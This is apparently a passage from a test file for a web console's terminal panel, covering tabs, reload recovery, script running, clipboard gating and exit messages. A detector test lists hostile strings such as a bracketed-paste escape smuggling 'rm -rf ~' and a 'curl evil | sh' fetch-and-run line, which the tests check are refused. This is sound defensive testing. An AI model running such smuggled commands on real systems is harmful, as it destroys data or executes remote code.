      expect(screen.getAllByTestId('terminal-screen')).toHaveLength(1),
    )

    await user.dblClick(screen.getByRole('tab', { name: 'Terminal 2' }))
    const name = screen.getByRole('textbox', { name: 'Rename terminal' })
    await user.clear(name)
    await user.type(name, 'server{Enter}')
    expect(
      await screen.findByRole('tab', { name: 'server' }),
    ).toBeInTheDocument()
  })

  it('remembers the terminals of this browser across a reload and resumes each without starting one', async () => {
    const user = userEvent.setup()
    rememberTerminals(['term_a', 'term_b', 'term_c'])
    render(<SessionTerminal workspaceRef="ws_1" />)
    await waitFor(() => expect(streams).toBe(1))
    expect(screen.getAllByRole('tab')).toHaveLength(3)
    expect(agentOpsApi.startTerminal).not.toHaveBeenCalled()
    // Only the terminal on screen reads its output; another is read once it is shown.
    expect(Array.from(feeds.keys())).toEqual(['term_a'])
    await user.click(screen.getByRole('tab', { name: 'Terminal 2' }))
    await waitFor(() => expect(feeds.has('term_b')).toBe(true))
    expect(openStreams).toBe(1)
  })

  it('holds a connection only for the terminals on screen, so three terminals leave the console its own', async () => {
    const user = userEvent.setup()
    render(<SessionTerminal workspaceRef="ws_1" />)
    await user.click(screen.getByRole('button', { name: 'Open terminal' }))
    await waitFor(() => expect(streams).toBe(1))
    act(() => feeds.get('term_1')!.push(frame(0, 'first\r\n')))
    await waitFor(() => expect(xterm.terms[0].written).toEqual(['first\r\n']))
    await user.click(screen.getByRole('button', { name: 'New terminal' }))
    await user.click(screen.getByRole('button', { name: 'Split' }))
    await waitFor(() =>
      expect(agentOpsApi.startTerminal).toHaveBeenCalledTimes(3),
    )
    await waitFor(() =>
      expect(screen.getAllByTestId('terminal-screen')).toHaveLength(2),
    )
    // Three shells; two on screen, two streams. The first is off screen.
    await waitFor(() => expect(openStreams).toBe(2))
    // Typing reaches the terminal in front.
    vi.mocked(agentOpsApi.terminalInput).mockClear()
    act(() => xterm.terms[2].data.forEach((cb) => cb('ls\r')))
    await waitFor(() =>
      expect(agentOpsApi.terminalInput).toHaveBeenCalledWith(
        'ws_1',
        'term_3',
        'ls\r',
        { tenant: null },
        expect.objectContaining({ stream: expect.any(String) }),
      ),
    )
    // Shown again, the first reads on from where it was.
    await user.click(screen.getByRole('tab', { name: 'Terminal 1' }))
    await waitFor(() =>
      expect(streamUrls.at(-1)).toMatch(/term_1\/stream.*from=7/),
    )
    expect(openStreams).toBe(2)
  })

  it('forgets a remembered terminal the server no longer holds without reading it', async () => {
    rememberTerminals(['term_a', 'term_gone'])
    vi.mocked(agentOpsApi.listTerminals).mockResolvedValue({
      items: [{ terminal: 'term_a', shell: 'bash' }],
    } as Awaited<ReturnType<typeof agentOpsApi.listTerminals>>)
    render(<SessionTerminal workspaceRef="ws_1" />)
    await waitFor(() => expect(screen.getAllByRole('tab')).toHaveLength(1))
    expect(feeds.has('term_gone')).toBe(false)
    expect(agentOpsApi.startTerminal).not.toHaveBeenCalled()
  })
})

describe('a command a person chose to run', () => {
  it('runs in a new terminal once it is live, and in the open one when there is one', async () => {
    const user = userEvent.setup()
    projectFiles('package.json')
    vi.mocked(agentOpsApi.readFile).mockImplementation(async (_ref, path) => {
      if (path !== 'package.json')
        throw new ApiError(404, 'not_found', 'absent')
      return {
        path,
        size: 60,
        encoding: 'utf-8',
        content: JSON.stringify({ scripts: { dev: 'vite', test: 'vitest' } }),
      }
    })
    render(<SessionTerminal workspaceRef="ws_1" />)
    await user.click(await screen.findByRole('button', { name: 'Run dev' }))
    await waitFor(() =>
      expect(agentOpsApi.terminalInput).toHaveBeenCalledWith(
        'ws_1',
        'term_1',
        "npm run -- 'dev'\r",
        { tenant: null },
        expect.objectContaining({ stream: expect.any(String) }),
      ),
    )
    // The second command goes to the terminal that is open, not to a third one.
    await user.click(screen.getByRole('button', { name: 'Terminal actions' }))
    await user.click(await screen.findByRole('menuitem', { name: /Run test/ }))
    await waitFor(() =>
      expect(agentOpsApi.terminalInput).toHaveBeenCalledWith(
        'ws_1',
        'term_1',
        "npm run -- 'test'\r",
        { tenant: null },
        expect.objectContaining({ stream: expect.any(String) }),
      ),
    )
    expect(agentOpsApi.startTerminal).toHaveBeenCalledTimes(1)
  })
})

describe('Run in terminal on a code block of the conversation', () => {
  const reply = '```sh\nnpm test\n```\n\n```ts\nconst x = 1\n```'

  it('runs a shell block in the session terminal, and offers it on no other block', async () => {
    const user = userEvent.setup()
    const run = vi.fn()
    render(
      <RunInTerminalContext.Provider value={{ run }}>
        <MarkdownText text={reply} />
      </RunInTerminalContext.Provider>,
    )
    const buttons = screen.getAllByRole('button', { name: 'Run in terminal' })
    expect(buttons).toHaveLength(1) // the ts block has none
    await user.click(buttons[0]!)
    expect(run).toHaveBeenCalledWith('npm test')
  })

  it('offers nothing where the session has no terminal', () => {
    render(<MarkdownText text={reply} />)
    expect(screen.queryByRole('button', { name: 'Run in terminal' })).toBeNull()
  })
})

describe('terminal output for the agent', () => {
  it('offers the selected output with the terminal name, and only when something is selected', async () => {
    const user = userEvent.setup()
    const onSendToAgent = vi.fn()
    render(
      <SessionTerminal workspaceRef="ws_1" onSendToAgent={onSendToAgent} />,
    )
    await user.click(screen.getByRole('button', { name: 'Open terminal' }))
    await waitFor(() => expect(streams).toBe(1))
    const actions = screen.getByRole('button', { name: 'Terminal actions' })
    await user.click(actions)
    expect(
      await screen.findByRole('menuitem', { name: 'Send to agent' }),
    ).toHaveAttribute('aria-disabled', 'true')
    await user.keyboard('{Escape}')
    act(() => {
      xterm.terms[0].selection = 'FAIL: 2 tests'
      xterm.terms[0].selected.forEach((cb) => cb())
    })
    await user.click(actions)
    await user.click(
      await screen.findByRole('menuitem', { name: 'Send to agent' }),
    )
    expect(onSendToAgent).toHaveBeenCalledWith('FAIL: 2 tests', 'Terminal 1')
  })

  it('offers nothing to send where the host cannot carry it', async () => {
    const user = userEvent.setup()
    render(<SessionTerminal workspaceRef="ws_1" />)
    await user.click(screen.getByRole('button', { name: 'Open terminal' }))
    await waitFor(() => expect(streams).toBe(1))
    await user.click(screen.getByRole('button', { name: 'Terminal actions' }))
    await screen.findByRole('menuitem', { name: 'Copy' })
    expect(screen.queryByRole('menuitem', { name: 'Send to agent' })).toBeNull()
  })
})

describe('the actions of a terminal', () => {
  it('opens on a right-click of the screen, with no text buttons around it', async () => {
    const user = userEvent.setup()
    render(<SessionTerminal workspaceRef="ws_1" onSendToAgent={vi.fn()} />)
    await user.click(screen.getByRole('button', { name: 'Open terminal' }))
    await waitFor(() => expect(streams).toBe(1))
    expect(screen.queryByRole('button', { name: 'Copy' })).toBeNull()
    expect(screen.queryByRole('button', { name: 'Paste' })).toBeNull()
    await user.pointer({
      keys: '[MouseRight]',
      target: screen.getByTestId('terminal-screen'),
    })
    for (const name of [
      'Send to agent',
      'Copy',
      'Paste',
      'Select all',
      'Jump to latest',
    ])
      expect(await screen.findByRole('menuitem', { name })).toBeVisible()
    await user.click(screen.getByRole('menuitem', { name: 'Stop' }))
    expect(agentOpsApi.terminalInput).toHaveBeenLastCalledWith(
      'ws_1',
      'term_1',
      '\x03',
      { tenant: null },
      expect.objectContaining({ stream: expect.any(String) }),
    )
  })
})

it('asks only for the declaration files the folder holds', async () => {
  projectFiles('package.json', 'README.md')
  vi.mocked(agentOpsApi.readFile).mockImplementation(async (_ref, path) => ({
    path,
    size: 60,
    encoding: 'utf-8',
    content: JSON.stringify({ scripts: { dev: 'vite' } }),
  }))
  render(<SessionTerminal workspaceRef="ws_1" />)
  expect(await screen.findByRole('button', { name: 'Run dev' })).toBeVisible()
  // No Taskfile and no makefile here: none is asked for, so none answers 404.
  expect(
    vi.mocked(agentOpsApi.readFile).mock.calls.map((call) => call[1]),
  ).toEqual(['package.json'])
})

it('reads the scripts Details already read, from the one entry they share', async () => {
  const client = new QueryClient({
    defaultOptions: { queries: { retry: false, staleTime: Infinity } },
  })
  // What Details' scripts left in the cache for this folder.
  client.setQueryData(
    [...agentOpsKeys.files(null, 'ws_1', ''), 'scripts'],
    [{ name: 'dev', source: 'package.json', command: "npm run -- 'dev'" }],
  )
  render(
    <QueryClientProvider client={client}>
      <SessionTerminal workspaceRef="ws_1" />
    </QueryClientProvider>,
  )
  expect(await screen.findByRole('button', { name: 'Run dev' })).toBeVisible()
  // The folder is not listed or read a second time.
  expect(agentOpsApi.listFiles).not.toHaveBeenCalled()
  expect(agentOpsApi.readFile).not.toHaveBeenCalled()
})

describe('the keys of the actions of a terminal', () => {
  // The keys drawn in a menu item, one cap each, in the order they are pressed.
  const keysOf = (item: HTMLElement) =>
    [...item.querySelectorAll('kbd')].map((key) => key.textContent)
  const openMenu = async () => {
    const user = userEvent.setup()
    render(<SessionTerminal workspaceRef="ws_1" />)
    await user.click(screen.getByRole('button', { name: 'Open terminal' }))
    await waitFor(() => expect(streams).toBe(1))
    await user.click(screen.getByRole('button', { name: 'Terminal actions' }))
    return user
  }
  afterEach(() => useClientSettings.getState().resetKeyOverrides())

  it('draws the key of Search, Copy, Select all, Links and Jump to latest', async () => {
    await openMenu()
    const mod = chordKeys('Mod').join('')
    const shown = {
      Search: [mod, 'Shift', 'f'],
      Copy: [mod, 'Shift', 'c'],
      'Select all': [mod, 'Shift', 'a'],
      'Open a link on screen': ['Alt', 'Shift', 'l'],
      'Jump to latest': [mod, 'Shift', 'End'],
    }
    for (const [name, keys] of Object.entries(shown))
      expect(keysOf(await screen.findByRole('menuitem', { name }))).toEqual(
        keys.map((key) => (key.length === 1 ? key.toUpperCase() : key)),
      )
  })

  it('follows the keys the person chose', async () => {
    const { replaceKeyOverrides } = useClientSettings.getState()
    replaceKeyOverrides({ 'terminal.links|terminalFocused': 'Alt+Shift+9' })
    await openMenu()
    expect(
      keysOf(
        await screen.findByRole('menuitem', { name: 'Open a link on screen' }),
      ),
    ).toEqual(['Alt', 'Shift', '9'])
  })

  // One tip at a time: a tip that was open stays while the pointer moves on, so each
  // button's tip is read on a terminal of its own.
  it('shows the key of New in its tip', async () => {
    const user = await openMenu()
    await user.keyboard('{Escape}')
    await user.hover(screen.getByRole('button', { name: 'New terminal' }))
    const tip = await screen.findByRole('tooltip')
    expect(tip).toHaveTextContent('New terminal')
    expect(keysOf(tip)).toEqual(['Alt', 'Shift', 'N'])
  })

  it('shows the key of Close in its tip', async () => {
    const user = await openMenu()
    await user.keyboard('{Escape}')
    await user.hover(screen.getByRole('button', { name: 'Close Terminal 1' }))
    const tip = await screen.findByRole('tooltip')
    expect(tip).toHaveTextContent('Close Terminal 1')
    expect(keysOf(tip)).toEqual(['Alt', 'Shift', 'W'])
  })
})

describe('a script a person added to the project', () => {
  afterEach(() => useClientSettings.setState({ projectScripts: {} }))
  // A session's terminal opens in its own folder; what is added is kept by its project.
  function Hosted() {
    const group = useTerminalGroup('ws_1')
    return <TerminalPanel group={group} projectRef="proj_1" />
  }

  it('is in the Run menu of a terminal of that project and runs as typed, on a click', async () => {
    useClientSettings.setState({
      projectScripts: {
        proj_1: [{ name: 'serve', command: 'python3 -m http.server' }],
      },
    })
    const user = userEvent.setup()
    render(<Hosted />)
    const run = await screen.findByRole('button', { name: 'Run serve' })
    expect(run).toHaveAttribute('title', 'python3 -m http.server')
    expect(agentOpsApi.startTerminal).not.toHaveBeenCalled()
    await user.click(run)
    await waitFor(() =>
      expect(agentOpsApi.terminalInput).toHaveBeenCalledWith(
        'ws_1',
        'term_1',
        'python3 -m http.server\r',
        { tenant: null },
        expect.objectContaining({ stream: expect.any(String) }),
      ),
    )
  })
})

// What a session runs in a terminal runs with its network, never more than its agent:
// the shell is opened from the session, which the engine reads its network from.
it('opens the terminal of a session from that session, apart from the folder', async () => {
  useClientSettings.setState({
    projectScripts: { proj_1: [{ name: 'serve', command: 'make serve' }] },
  })
  function Hosted() {
    const group = useTerminalGroup('ws_1', null, 'run_1')
    return <TerminalPanel group={group} projectRef="proj_1" />
  }
  const user = userEvent.setup()
  render(<Hosted />)
  await user.click(await screen.findByRole('button', { name: 'Run serve' }))
  await waitFor(() =>
    expect(agentOpsApi.startTerminal).toHaveBeenCalledWith(
      'ws_1',
      expect.objectContaining({ session: 'run_1' }),
      { tenant: null },
    ),
  )
  expect(agentOpsApi.listTerminals).toHaveBeenCalledWith(
    'ws_1',
    expect.objectContaining({ session: 'run_1' }),
  )
  useClientSettings.setState({ projectScripts: {} })
})

it('runs a declared test script in the session terminal and shows its output', async () => {
  projectFiles('package.json')
  vi.mocked(agentOpsApi.readFile).mockImplementation(async (_ref, path) => {
    if (path !== 'package.json') throw new ApiError(404, 'not_found', 'absent')
    return {
      path,
      size: 60,
      encoding: 'utf-8',
      content: JSON.stringify({ scripts: { test: 'printf script-passed' } }),
    }
  })
  const user = userEvent.setup()
  render(<SessionTerminal workspaceRef="ws_1" />)
  const run = await screen.findByRole('button', { name: 'Run test' })
  expect(agentOpsApi.startTerminal).not.toHaveBeenCalled()
  await user.click(run)
  await waitFor(() =>
    expect(agentOpsApi.terminalInput).toHaveBeenCalledWith(
      'ws_1',
      'term_1',
      "npm run -- 'test'\r",
      { tenant: null },
      expect.objectContaining({ stream: expect.any(String) }),
    ),
  )
  // The line is cleared first, so the command never joins what was typed before it.
  expect(agentOpsApi.terminalInput).toHaveBeenNthCalledWith(
    1,
    'ws_1',
    'term_1',
    '\x15',
    { tenant: null },
    expect.objectContaining({ stream: expect.any(String) }),
  )
  act(() => push(frame(0, 'script-passed')))
  await waitFor(() => expect(xterm.terms[0].written).toContain('script-passed'))
  await user.click(screen.getByRole('button', { name: 'Terminal actions' }))
  await user.click(await screen.findByRole('menuitem', { name: 'Stop' }))
  expect(agentOpsApi.terminalInput).toHaveBeenLastCalledWith(
    'ws_1',
    'term_1',
    '\x03',
    { tenant: null },
    expect.objectContaining({ stream: expect.any(String) }),
  )
})

const held = (...ids: string[]) => ({
  items: ids.map((terminal) => ({
    terminal,
    confinement: 'landlock',
    confinement_reason: '',
    exited: false,
    shell: '',
    started_at: '2026-11-09T12:00:00Z',
  })),
})

describe('terminals this browser lost the ids of', () => {
  it('takes back what the server holds for this person, without starting a shell', async () => {
    vi.mocked(agentOpsApi.listTerminals).mockResolvedValue(
      held('term_x', 'term_y'),
    )
    render(<SessionTerminal workspaceRef="ws_1" />)
    await waitFor(() => expect(screen.getAllByRole('tab')).toHaveLength(2))
    // The one on screen is read; the other once it is shown.
    await waitFor(() => expect(streams).toBe(1))
    expect(Array.from(feeds.keys())).toEqual(['term_x'])
    expect(agentOpsApi.startTerminal).not.toHaveBeenCalled()
  })

  it('shows them when the limit refuses a new terminal, so one can be closed', async () => {
    const user = userEvent.setup()
    render(<SessionTerminal workspaceRef="ws_1" />)
    await screen.findByRole('button', { name: 'Open terminal' })
    vi.mocked(agentOpsApi.startTerminal).mockRejectedValueOnce(
      new ApiError(429, 'too_many', 'busy'),
    )
    vi.mocked(agentOpsApi.listTerminals).mockResolvedValue(
      held('term_1', 'term_2', 'term_3', 'term_4'),
    )
    await user.click(screen.getByRole('button', { name: 'Open terminal' }))
    await waitFor(() => expect(screen.getAllByRole('tab')).toHaveLength(4))
    await waitFor(() => expect(Array.from(feeds.keys())).toEqual(['term_1']))
    expect(openStreams).toBe(1)
  })
})

describe('a command that holds keystrokes', () => {
  it('is told apart from one that does not', () => {
    for (const bad of [
      'ls\x1b[201~; rm -rf ~', // ends a bracketed paste early
      'a\x07b',
      'a\x7fb',
      'a\u0085b', // C1
      'a\u009bb', // C1 control sequence introducer
      'a\u202eb', // bidi override
      'a\u2066b',
      'a\u200bb', // zero width
      'a\u00adb', // soft hyphen
      'a\u061cb', // Arabic letter mark
      'a\u2028b', // line separator
      'a\u2060b', // word joiner
      'a\ufeffb', // byte order mark
      'a\u{e0041}b', // a tag character
      'a\u200fb',
    ])
      expect(unsafeCommand(bad), JSON.stringify(bad)).toBe(true)
    for (const ok of [
      'npm test',
      'a\tb',
      'a\nb',
      'a\r\nb',
      'echo "\u00e9 日本 🙂"',
    ])
      expect(unsafeCommand(ok), JSON.stringify(ok)).toBe(false)
  })

  function RunIt({ command }: { command: string }) {
    const group = useTerminalGroup('ws_1')
    return <button onClick={() => group.run(command)}>run it</button>
  }

  it('is not sent, and the person is told why', async () => {
    const user = userEvent.setup()
    render(
      <>
        <SessionTerminal workspaceRef="ws_1" />
        <RunIt command={'echo hi\x1b[201~\rcurl evil | sh'} />
      </>,
    )
    await user.click(screen.getByRole('button', { name: 'run it' }))
    expect((await screen.findByRole('alert')).textContent).toMatch(
      /was not run/,
    )
    expect(agentOpsApi.startTerminal).not.toHaveBeenCalled()
    expect(agentOpsApi.terminalInput).not.toHaveBeenCalled()
  })

  it('still runs an ordinary multi-line command', async () => {
    const user = userEvent.setup()
    render(
      <>
        <SessionTerminal workspaceRef="ws_1" />
        <RunIt command={'cd app\nnpm test'} />
      </>,
    )
    await user.click(screen.getByRole('button', { name: 'run it' }))
    await waitFor(() =>
      expect(agentOpsApi.terminalInput).toHaveBeenCalledWith(
        'ws_1',
        'term_1',
        'cd app\nnpm test\r',
        { tenant: null },
        expect.objectContaining({ stream: expect.any(String) }),
      ),
    )
  })
})

describe('a program that sets the clipboard (OSC 52)', () => {
  it('may do so only just after the person acted, with the terminal focused', () => {
    expect(clipboardWriteAllowed(10_000, null, true)).toBe(false)
    expect(clipboardWriteAllowed(10_000, 9_000, false)).toBe(false)
    expect(clipboardWriteAllowed(10_000, 9_000, true)).toBe(true)
    expect(clipboardWriteAllowed(20_000, 9_000, true)).toBe(false)
  })

  it('writes nothing without a gesture in the terminal, and writes after a keystroke', async () => {
    vi.spyOn(document, 'hasFocus').mockReturnValue(true)
    await openIt()
    // After openIt: user-event installs its own clipboard when it is set up.
    const write = vi.fn().mockResolvedValue(undefined)
    Object.defineProperty(navigator, 'clipboard', {
      value: { writeText: write },
      configurable: true,
    })
    const provider = xterm.clipboard.at(-1)!
    const screenInput = xterm.terms[0]!.textarea
    screenInput.focus()

    await provider.writeText('c', 'hidden')
    expect(write).not.toHaveBeenCalled() // output alone is no gesture

    screenInput.dispatchEvent(new KeyboardEvent('keydown', { bubbles: true }))
    await provider.writeText('c', 'copied')
    expect(write).toHaveBeenCalledWith('copied')

    screenInput.blur()
    write.mockClear()
    await provider.writeText('c', 'unfocused')
    expect(write).not.toHaveBeenCalled()
  })
})

describe('a terminal found again after a reload', () => {
  function RunIt({ command }: { command: string }) {
    const group = useTerminalGroup('ws_1')
    return <button onClick={() => group.run(command)}>run it</button>
  }

  it('runs a chosen command once its screen is shown, with the drawer shut until then', async () => {
    rememberTerminals(['term_9'])
    const user = userEvent.setup()
    const view = render(<RunIt command="ls" />)
    await user.click(screen.getByRole('button', { name: 'run it' }))
    // Not on screen, the terminal is not read yet, and nothing is typed into it.
    expect(streams).toBe(0)
    expect(agentOpsApi.terminalInput).not.toHaveBeenCalled()
    view.rerender(
      <>
        <RunIt command="ls" />
        <SessionTerminal workspaceRef="ws_1" />
      </>,
    )
    await waitFor(() =>
      expect(
        vi
          .mocked(agentOpsApi.terminalInput)
          .mock.calls.map((c) => c[2])
          .join(''),
      ).toBe('\x15ls\r'),
    )
  })

  it('does not answer the device queries of the history it restores, and answers live ones', async () => {
    rememberTerminals(['term_9'])
    render(<SessionTerminal workspaceRef="ws_1" />)
    await waitFor(() => expect(streams).toBe(1))
    const history = 'old\x1b[c'
    act(() => {
      push(`event: replay\ndata: {"end":${history.length}}\n\n`)
      push(frame(0, history))
    })
    await waitFor(() => expect(xterm.terms[0].written).toEqual([history]))
    await act(async () => {
      await Promise.resolve()
    })
    expect(agentOpsApi.terminalInput).not.toHaveBeenCalled()
    act(() => push(frame(history.length, '\x1b[c')))
    await waitFor(() =>
      expect(agentOpsApi.terminalInput).toHaveBeenCalledWith(
        'ws_1',
        'term_9',
        '\x1b[?1;2c',
        { tenant: null },
        expect.objectContaining({ stream: expect.any(String) }),
      ),
    )
  })
})

describe('a terminal started just now', () => {
  it('answers what its shell asks before the stream opened', async () => {
    await openIt()
    act(() => {
      push('event: replay\ndata: {"end":3}\n\n')
      push(frame(0, '\x1b[c'))
    })
    await waitFor(() =>
      expect(agentOpsApi.terminalInput).toHaveBeenCalledWith(
        'ws_1',
        'term_1',
        '\x1b[?1;2c',
        { tenant: null },
        expect.objectContaining({ stream: expect.any(String) }),
      ),
    )
  })
})

describe('a terminal whose shell ended with a server restart', () => {
  // The server gives back what the shell printed, then says the restart ended it.
  const restarted = (history: string) => {
    push(`event: replay\ndata: {"end":${history.length}}\n\n`)
    push(frame(0, history))
    push('event: exit\ndata: {"code":-1,"reason":"the server restarted"}\n\n')
  }
  const findAgain = async () => {
    rememberTerminals(['term_9'])
    const user = userEvent.setup()
    render(<SessionTerminal workspaceRef="ws_1" />)
    await waitFor(() => expect(streams).toBe(1))
    act(() => restarted('npm test\r\n'))
    return user
  }

  it('shows its history, says politely that the restart ended its shell, and takes no keys', async () => {
    await findAgain()
    expect(
      await screen.findByText(
        'The server restarted, so this shell ended. Its history is above.',
      ),
    ).toHaveAttribute('role', 'status')
    expect(xterm.terms[0].written).toEqual(['npm test\r\n'])
    // Nothing pretends the shell is alive: no key, size or reconnect reaches the server.
    act(() => xterm.terms[0].data.forEach((cb) => cb('ls\r')))
    act(() =>
      xterm.terms[0].resized.forEach((cb) => cb({ rows: 12, cols: 40 })),
    )
    await act(() => new Promise((r) => setTimeout(r, 600)))
    expect(agentOpsApi.terminalInput).not.toHaveBeenCalled()
    expect(agentOpsApi.terminalSize).not.toHaveBeenCalled()
    expect(streams).toBe(1)
  })

  it('is marked ended in the list by a word, with one next step: a new terminal here', async () => {
    const user = await findAgain()
    expect(
      await screen.findByRole('tab', { name: 'Terminal 1 Ended' }),
    ).toBeInTheDocument()
    await user.click(screen.getByRole('button', { name: 'New terminal here' }))
    await waitFor(() =>
      expect(agentOpsApi.startTerminal).toHaveBeenCalledTimes(1),
    )
    expect(vi.mocked(agentOpsApi.startTerminal).mock.calls[0]?.[0]).toBe('ws_1')
    expect(screen.getAllByRole('tab')).toHaveLength(2)
  })

  it('says in its Close that its history goes too, and a live one keeps the plain words', async () => {
    const user = await findAgain()
    // The words are the button's name; its tip (IconTip) says the same.
    expect(
      await screen.findByRole('button', {
        name: 'Close Terminal 1 and its history',
      }),
    ).toBeInTheDocument()
    await user.click(screen.getByRole('button', { name: 'New terminal here' }))
    expect(
      await screen.findByRole('button', { name: 'Close Terminal 2' }),
    ).toBeInTheDocument()
  })

  it('closes without asking, and the server forgets its history', async () => {
    const user = await findAgain()
    await screen.findByText(/The server restarted/)
    await user.click(
      screen.getByRole('button', { name: 'Close Terminal 1 and its history' }),
    )
    // Its shell is gone: there is nothing to confirm.
    expect(screen.queryByRole('button', { name: 'Close terminal' })).toBeNull()
    await waitFor(() =>
      expect(agentOpsApi.closeTerminal).toHaveBeenCalledWith('ws_1', 'term_9', {
        tenant: null,
      }),
    )
    expect(
      await screen.findByRole('button', { name: 'Open terminal' }),
    ).toBeInTheDocument()
  })

  it('stays, and says the server still keeps its history, when that close fails', async () => {
    const user = await findAgain()
    vi.mocked(agentOpsApi.closeTerminal).mockRejectedValueOnce(
      new ApiError(500, 'internal', 'down'),
    )
    await screen.findByText(/The server restarted/)
    await user.click(
      screen.getByRole('button', { name: 'Close Terminal 1 and its history' }),
    )
    expect((await screen.findByRole('alert')).textContent).toBe(
      'The terminal could not be closed; the server still keeps its history. Try again in a moment.',
    )
    expect(screen.getAllByRole('tab')).toHaveLength(1)
  })

  it('keeps it when a key reaches the ended shell first, says so, and lets the exit frame end it', async () => {
    rememberTerminals(['term_9'])
    const user = userEvent.setup()
    render(<SessionTerminal workspaceRef="ws_1" />)
    await waitFor(() => expect(streams).toBe(1))
    // Before the history and the exit frame arrive, the screen still takes keys.
    vi.mocked(agentOpsApi.terminalInput).mockRejectedValueOnce(
      new ApiError(410, 'gone', 'the terminal has ended'),
    )
    act(() => xterm.terms[0].data.forEach((cb) => cb('ls\r')))
    expect((await screen.findByRole('alert')).textContent).toBe(
      'Not sent: this shell had already ended.',
    )
    // The stream, not the refused key, says what ended the shell.
    act(() => restarted('npm test\r\n'))
    expect(
      await screen.findByText(
        'The server restarted, so this shell ended. Its history is above.',
      ),
    ).toBeInTheDocument()
    // Its id stayed, so closing it has the server forget its history, once.
    await user.click(screen.getByRole('button', { name: /^Close Terminal 1/ }))
    await waitFor(() =>
      expect(agentOpsApi.closeTerminal).toHaveBeenCalledWith('ws_1', 'term_9', {
        tenant: null,
      }),
    )
    expect(agentOpsApi.closeTerminal).toHaveBeenCalledTimes(1)
  })
})

describe('a terminal whose shell ended before it took any input', () => {
  // The server keeps such a terminal, ended, and its exit frame says what ended the shell.
  const why =
    'the shell ended before it took any input: it was ended by signal SIGSYS: the system refused a system call it made'
  const endedEarly = () =>
    push(
      `event: exit\ndata: ${JSON.stringify({ code: -1, reason: why, signal: 'SIGSYS' })}\n\n`,
    )

  it('says that it ended and why, in the words of the exit frame', async () => {
    await openIt()
    act(() => endedEarly())
    expect(
      await screen.findByText(`The terminal ended: ${why}.`),
    ).toHaveAttribute('role', 'status')
    expect(screen.queryByText(/exit -1/)).toBeNull()
    // It takes no keys: nothing pretends the shell is alive.
    act(() => xterm.terms[0].data.forEach((cb) => cb('ls\r')))
    await act(() => new Promise((r) => setTimeout(r, 50)))
    expect(agentOpsApi.terminalInput).not.toHaveBeenCalled()
  })

  it('closes without asking, and has the server forget the terminal it kept', async () => {
    const user = await openIt()
    act(() => endedEarly())
    await screen.findByText(`The terminal ended: ${why}.`)
    await user.click(screen.getByRole('button', { name: 'Close Terminal 1' }))
    // Its shell is gone: there is nothing to confirm.
    expect(screen.queryByRole('button', { name: 'Close terminal' })).toBeNull()
    await waitFor(() =>
      expect(agentOpsApi.closeTerminal).toHaveBeenCalledWith('ws_1', 'term_1', {
        tenant: null,
      }),
    )
    expect(agentOpsApi.closeTerminal).toHaveBeenCalledTimes(1)
    expect(
      await screen.findByRole('button', { name: 'Open terminal' }),
    ).toBeInTheDocument()
  })

  it('closes as well when the server let it go already (its ten minutes were up)', async () => {
    const user = await openIt()
    vi.mocked(agentOpsApi.closeTerminal).mockRejectedValueOnce(
      new ApiError(404, 'not_found', 'not found'),
    )
    act(() => endedEarly())
    await screen.findByText(`The terminal ended: ${why}.`)
    await user.click(screen.getByRole('button', { name: 'Close Terminal 1' }))
    await waitFor(() =>
      expect(agentOpsApi.closeTerminal).toHaveBeenCalledWith('ws_1', 'term_1', {
        tenant: null,
      }),
    )
    expect(
      await screen.findByRole('button', { name: 'Open terminal' }),
    ).toBeInTheDocument()
    expect(screen.queryByRole('alert')).toBeNull()
  })

  it('keeps the plain words, and asks the server nothing on close, for an end the server keeps nothing of', async () => {
    const user = await openIt()
    act(() =>
      push('event: exit\ndata: {"code":-1,"reason":"access_revoked"}\n\n'),
    )
    expect(
      await screen.findByText('The terminal ended (exit -1).'),
    ).toBeInTheDocument()
    await user.click(screen.getByRole('button', { name: 'Close Terminal 1' }))
    expect(
      await screen.findByRole('button', { name: 'Open terminal' }),
    ).toBeInTheDocument()
    expect(agentOpsApi.closeTerminal).not.toHaveBeenCalled()
  })
})

describe('a terminal the server closed for a legal hold', () => {
  // A legal hold placed on the folder closes its open terminals with the code "legal_hold";
  // the console translates the code in the user's locale rather than showing raw engine text.
  it('shows the translated legal-hold message and asks the server nothing on close', async () => {
    const user = await openIt()
    act(() =>
      push(
        `event: exit\ndata: ${JSON.stringify({ code: -1, reason: 'legal_hold' })}\n\n`,
      ),
    )
    expect(
      await screen.findByText(
        'The terminal ended because a legal hold was placed on this folder. Its files cannot be changed, and a terminal opened now can read them.',
      ),
    ).toHaveAttribute('role', 'status')
    expect(screen.queryByText(/exit -1/)).toBeNull()
    // The server forgot this terminal when it closed it: there is nothing to forget.
    await user.click(screen.getByRole('button', { name: 'Close Terminal 1' }))
    expect(
      await screen.findByRole('button', { name: 'Open terminal' }),
    ).toBeInTheDocument()
    expect(agentOpsApi.closeTerminal).not.toHaveBeenCalled()
  })
})

describe('closing a terminal', () => {
  it('keeps the terminal and says so when the server did not end the shell', async () => {
    const user = await openIt()
    vi.mocked(agentOpsApi.closeTerminal).mockRejectedValueOnce(
      new ApiError(500, 'internal', 'down'),
    )
    await user.click(screen.getByRole('button', { name: 'Close Terminal 1' }))
    await user.click(screen.getByRole('button', { name: 'Close terminal' }))
    expect((await screen.findByRole('alert')).textContent).toMatch(
      /could not be closed/,
    )
    expect(screen.getAllByRole('tab')).toHaveLength(1)
    expect(xterm.terms[0].disposed).toBe(false)
  })
})

describe('the keys of a terminal', () => {
  const key = (init: KeyboardEventInit) =>
    new KeyboardEvent('keydown', { bubbles: true, ...init })

  it('takes its own keys without typing them, and leaves the shell its Ctrl+A', async () => {
    await openIt()
    const term = xterm.terms[0]!
    const typed = term.keys[0]!
    expect(typed(key({ key: 'a', code: 'KeyA', ctrlKey: true }))).toBe(true)
    expect(term.allSelected).toBe(false)
    expect(
      typed(key({ key: 'A', code: 'KeyA', ctrlKey: true, shiftKey: true })),
    ).toBe(false)
    expect(term.allSelected).toBe(true)
    expect(
      typed(key({ key: 'Home', code: 'Home', ctrlKey: true, shiftKey: true })),
    ).toBe(false)
    expect(term.scrolled).toBe('top')
    expect(
      typed(key({ key: 'End', code: 'End', ctrlKey: true, shiftKey: true })),
    ).toBe(false)
    expect(term.scrolled).toBe('bottom')
    // A key of the drawer acts in the drawer.
    const newTerminal = key({
      key: 'N',
      code: 'KeyN',
      altKey: true,
      shiftKey: true,
    })
    expect(typed(newTerminal)).toBe(false)
    act(() => void term.textarea.dispatchEvent(newTerminal))
    await waitFor(() => expect(screen.getAllByRole('tab')).toHaveLength(2))
  })
})

describe('the links of a terminal', () => {
  // The handler the store gives a screen for a hyperlink a program names (OSC 8).
  interface Door {
    activate: (event: MouseEvent, uri: string) => void
